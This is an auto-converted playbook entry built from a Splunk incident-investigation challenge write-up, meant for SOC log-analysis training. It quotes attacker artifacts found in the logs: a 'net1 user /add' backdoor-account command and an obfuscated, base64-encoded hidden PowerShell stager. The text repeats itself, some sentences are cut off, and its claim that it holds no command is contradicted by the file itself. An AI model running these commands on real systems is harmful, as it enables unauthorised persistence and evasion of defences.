---
id: challenge-investigating-with-splunk-7a1965
name: Investigating with Splunk
description: SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Room Machine Before moving forward, deploy the machine. When you deploy the machine, it will be assign
category: web
triggers: [investigating with splunk, general, unknown, investigating, splunk]
tools: [cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-76167454e68c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Investigating with Splunk

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-76167454e68c.json` (`TECH-A042A79708218696`)
**Source validation:** `imported`

## When to use

- Investigating with Splunk
- general
- Unknown

## Steps

### 1. Investigating with Splunk

SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Ro Documented artifact: @version: 1 AccountName: SYSTEM AccountType: User Category: Process Create (rule: ProcessCreate) Channel: Microsoft-Windows-Sysmon/Operational CommandLine: C:\windows\system32\net1 user /add A1berto paw0rd1 Company: Microsoft Corporation CurrentDirectory: C:\windows\system32\ Description: Net Command Domain: NT AUTHORITY EventID: 1 EventReceivedTime: 2022-02-14 08:06:02 EventTime: 2022-02-14 08:06:02 EventType: INFO ExecutionProcessID: 3348 FileVersion: 10.0.18362.997 (WinB

### 2. Investigating with Splunk (command 2)

SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Ro Documented artifact: HostApplication=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -noP -sta -w 1 -enc SQBGACgAJABQAFMAVgBlAHIAUwBJAG8AbgBUAGEAYgBMAGUALgBQAFMAVgBFAHIAUwBJAE8ATgAuAE0AYQBKAE8AUgAgAC0ARwBlACAAMwApAHsAJAAxADEAQgBEADgAPQBbAHIAZQBGAF0ALgBBAFMAcwBlAE0AYgBsAHkALgBHAGUAdABUAHkAUABFACgAJwBTAHkAcwB0AGUAbQAuAE0AYQBuAGEAZwBlAG0AZQBuAHQALgBBAHUAdABvAG0AYQB0AGkAbwBuAC4AVQB0AGkAbABzACcAKQAuACIARwBFAFQARgBJAGUAYABsAGQAIgAoACcAYwBhAGMAaABlAGQARwByAG8AdQBwAFAAbwBsAGkAYwB5AFMAZQB0AHQA

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
